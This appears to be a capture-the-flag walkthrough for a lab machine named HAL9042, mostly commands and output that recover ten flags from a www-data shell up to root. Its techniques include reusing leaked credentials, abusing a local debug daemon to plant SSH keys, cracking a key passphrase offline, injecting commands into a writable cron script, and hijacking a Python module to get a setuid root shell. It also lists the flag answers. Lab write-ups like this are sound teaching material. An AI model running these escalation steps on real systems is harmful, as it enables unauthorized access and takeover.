# Walkthrough

Step by step recovery of every mandatory flag, starting from a `www-data`
shell obtained through either web entry technique in `writeup1/` or
`writeup2/`.

The 10 mandatory flags are dispensed by a small broker called `flagd`.
Understanding it first makes the rest of the walkthrough short.

Flag broker helper (used at every level, connect as the matching user):

```bash
F(){ python3 -c "import socket,sys;s=socket.socket(socket.AF_UNIX);s.connect('/run/flagd/$1');sys.stdout.write(s.recv(4096).decode())"; }
```

═══════════════════════════════════════════════════════════════════════════════
## STEP 0, how we discovered the flag broker
═══════════════════════════════════════════════════════════════════════════════

We did not know about flagd in advance. This is exactly what we did, in
order.

**0.1** First instinct, grep the whole disk for flags:

```bash
grep -rho 'FLAG{[^}]*}' / 2>/dev/null | sort -u
```

**What we found.** Only the decoy `FLAG{n1c3_try_but_th4ts_n0t_h0w_th1s_w0rks}`
and placeholders like `FLAG{__set_via_EnvironmentFile__}`. No real flags in
any file.

**0.2** Checked the obvious decoy paths from `robots.txt` (`/flag`, `/root`,
home dirs). All either decoys or unreadable. So the flags are not stored as
files.

**0.3** Conclusion, something serves them dynamically. Enumerate services:

```bash
ls /etc/systemd/system | grep flagd
cat /etc/systemd/system/flagd.service
```

**What we found.** The unit names itself:

```
Description=HAL9042 flag broker (uid-gated unix sockets)
ExecStart=/usr/local/sbin/flagd
RuntimeDirectory=flagd
```

It creates sockets under `/run/flagd/`.

**0.4** List the sockets:

```bash
ls -la /run/flagd/
# www.sock  paco.sock  wil.sock  sophie.sock  ol.sock
```

**0.5** Poke one to learn the rules:

```bash
F www.sock       # as www-data (uid 33), we get flags back
F paco.sock      # as www-data, "ERROR: unauthorized. expected uid=1001, got uid=33."
```

That error is the whole mechanism. `flagd` checks the peer credentials of
the connecting process and only hands over the flag whose socket matches
the caller's uid. So the rule is simple:

> Become a user, connect to that user's socket, get that level's flag.

═══════════════════════════════════════════════════════════════════════════════
## FLAGS 1 to 4, www-data level
═══════════════════════════════════════════════════════════════════════════════

**Step 1.** We already are www-data (uid 33). Ask the broker for our level:

```bash
F www.sock
```

**What we find.** Four flags at once, this level bundles them:

```
FLAG{r3c0n_1s_k1ng}
FLAG{g1t_n3v3r_f0rg3ts}
FLAG{s3m1_bl1nd_st1ll_burns}
FLAG{www_d4t4_1s_just_th3_b3g1nn1ng}
```

═══════════════════════════════════════════════════════════════════════════════
## FLAG 5, become paco
═══════════════════════════════════════════════════════════════════════════════

**Step 1.** Look through the developer's home for leftovers:

```bash
ls -la /home/paco
cat /home/paco/.env.old
```

**What we find.** An old environment file with plaintext credentials:

```
SSH_USER=paco
SSH_PASS=Pac0_H4L_dev!
```

**Step 2.** Log in as paco (SSH on port 6060) with that password.

**Step 3.** Ask the broker as paco:

```bash
F paco.sock
# FLAG{p4c0_l3ft_th3_k3ys_und3r_th3_m4t}
```

═══════════════════════════════════════════════════════════════════════════════
## FLAG 6, become wil
═══════════════════════════════════════════════════════════════════════════════

**Step 1.** Read paco's shell history for a hint:

```bash
cat /home/paco/.bash_history
```

**What we find.** `echo "DEBUG:id" | nc 127.0.0.1 7042`, so a daemon on
port 7042.

**Step 2.** Check who runs it and probe it:

```bash
ss -lntp | grep 7042             # 127.0.0.1:7042, process "daemon"
printf 'DEBUG:id\n' | nc 127.0.0.1 7042
```

**What we find.** It runs commands as wil (uid=1002, groups include
`evalops`). The `DEBUG:` prefix is command execution as wil. Use it to drop
an SSH key for persistent access:

```bash
printf 'DEBUG:mkdir -p /home/wil/.ssh && echo "<pubkey>" >> /home/wil/.ssh/authorized_keys\n' \
  | nc 127.0.0.1 7042
```

**Step 3.** Log in as wil, then:

```bash
F wil.sock
# FLAG{d3bug_m0d3_1s_4_f34tur3_r1ght}
cat /home/wil/data/.key_part
# key fragment 2 = 847_4n0m4l13s   (save it)
```

═══════════════════════════════════════════════════════════════════════════════
## FLAG 7, become sophie
═══════════════════════════════════════════════════════════════════════════════

**Step 1.** As wil, look in `~/.ssh` and read the notes:

```bash
ls -la /home/wil/.ssh
cat /home/wil/notes/*
```

**What we find.** `id_rsa_sophie.enc`, sophie's encrypted SSH key, and a
note saying the passphrase is "the most common password in the world".

**Step 2.** Crack the passphrase offline. This is allowed by the subject
because the material is captured, not brute forced against the live SSH
service.

```bash
ssh2john id_rsa_sophie.enc > s.john
john --wordlist=/usr/share/wordlists/rockyou.txt s.john
# iloveyou
ssh-keygen -p -P iloveyou -N '' -f id_rsa_sophie.enc
```

**Step 3.** Log in as sophie, then:

```bash
F sophie.sock
# FLAG{w1l_kn3w_f1rst_n0b0dy_l1st3n3d}
cat /home/sophie/drafts/.key_part
# key fragment 3 = S0ph13_J14   (save it)
```

═══════════════════════════════════════════════════════════════════════════════
## FLAG 8, become ol
═══════════════════════════════════════════════════════════════════════════════

**Step 1.** As wil we are in group `evalops`. Find what that group can
write:

```bash
find / -group evalops 2>/dev/null
# /home/ol/scripts/check.sh
ls -l /home/ol/scripts/check.sh
# -rwxrwxr-x ol:evalops
```

**What we find.** ol's cron runs `check.sh` every five minutes, and our
group can write it.

**Step 2.** Append a payload (install our key) and wait one cron tick,
five minutes maximum:

```bash
echo 'mkdir -p /home/ol/.ssh; echo "<pubkey>" >> /home/ol/.ssh/authorized_keys' \
  >> /home/ol/scripts/check.sh
```

**Step 3.** Log in as ol, then:

```bash
F ol.sock
# FLAG{cr0n_j0bs_4r3_tr4ps_4nd_g1fts}
cat /home/ol/.config/.key_part
# key fragment 1 = M0ul1n3tt3   (save it)
```

═══════════════════════════════════════════════════════════════════════════════
## FLAG 9, decrypt the sealed report
═══════════════════════════════════════════════════════════════════════════════

**Step 1.** Get the fourth fragment, left by the deleted user xavier in
/tmp:

```bash
cat /tmp/.xn/.key_part
# fragment 4 = uid1337
```

**What we have now.** All four parts:
p1 = `M0ul1n3tt3` (ol), p2 = `847_4n0m4l13s` (wil),
p3 = `S0ph13_J14` (sophie), p4 = `uid1337` (xavier).

**Step 2.** Derive the AES key (`sha256` of the four joined in order) and
decrypt:

```bash
KEY=$(printf '%s%s%s%s' M0ul1n3tt3 847_4n0m4l13s S0ph13_J14 uid1337 \
      | sha256sum | cut -d' ' -f1)
openssl enc -d -aes-256-ecb -K "$KEY" \
    -in /home/ol/rapport/rapport_final.enc \
  | grep -oE 'FLAG\{[^}]+\}'
# FLAG{x4v13r_w4s_3r4s3d_but_n0t_g0n3}
```

═══════════════════════════════════════════════════════════════════════════════
## FLAG 10, root
═══════════════════════════════════════════════════════════════════════════════

**Step 1.** As ol, check sudo:

```bash
sudo -l
# (root) NOPASSWD: /opt/hal9042/scripts/report.py
```

**Step 2.** See what that script imports and whether we can write it:

```bash
grep import /opt/hal9042/scripts/report.py
# imports moulai_utils from /opt/hal9042/lib
ls -ld /opt/hal9042/lib
id
# dir is group hal9042 writable, ol is in hal9042
```

**What we find.** report.py runs as root and imports a module from a
directory we can write.

**Step 3.** Overwrite the module, then run the sudo script to trigger it:

```bash
echo 'import os; os.system("cp /bin/bash /tmp/.rb; chmod +s /tmp/.rb")' \
  > /opt/hal9042/lib/moulai_utils.py
echo 'def count_today(): return 0' >> /opt/hal9042/lib/moulai_utils.py
sudo -n /opt/hal9042/scripts/report.py
/tmp/.rb -p        # euid=0(root)
```

**Step 4.** The root flag is in a password protected PDF. The password is
in sophie's shell history because she sealed the file herself:

```bash
grep qpdf /home/sophie/.bash_history
# qpdf --encrypt "Pr0j3tF0rk_J14" "Pr0j3tF0rk_J14" 256 -- fork_draft.pdf PROJET_FORK_HAL9042.pdf
pdftotext -upw 'Pr0j3tF0rk_J14' /root/PROJET_FORK_HAL9042.pdf -
# FLAG{m0ul1n3tt3_w4s_n3v3r_ju5t_4_scr1pt}
```
